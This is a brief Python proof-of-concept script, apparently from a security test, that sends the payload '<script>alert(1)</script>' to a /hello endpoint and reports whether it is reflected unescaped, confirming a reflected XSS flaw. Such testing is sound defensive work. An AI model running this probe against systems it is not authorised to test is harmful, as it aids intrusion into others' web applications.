#!/usr/bin/env python3
# PoC XSS-1 — reflected XSS. Checks the payload is reflected unescaped. Safe: no exec.
import sys, urllib.parse, urllib.request
base = sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:8099"
payload = "<script>alert(1)</script>"
url = base + "/hello?name=" + urllib.parse.quote(payload)
body = urllib.request.urlopen(url, timeout=10).read().decode()
print("PWNED: payload reflected unescaped" if payload in body else "no-repro")
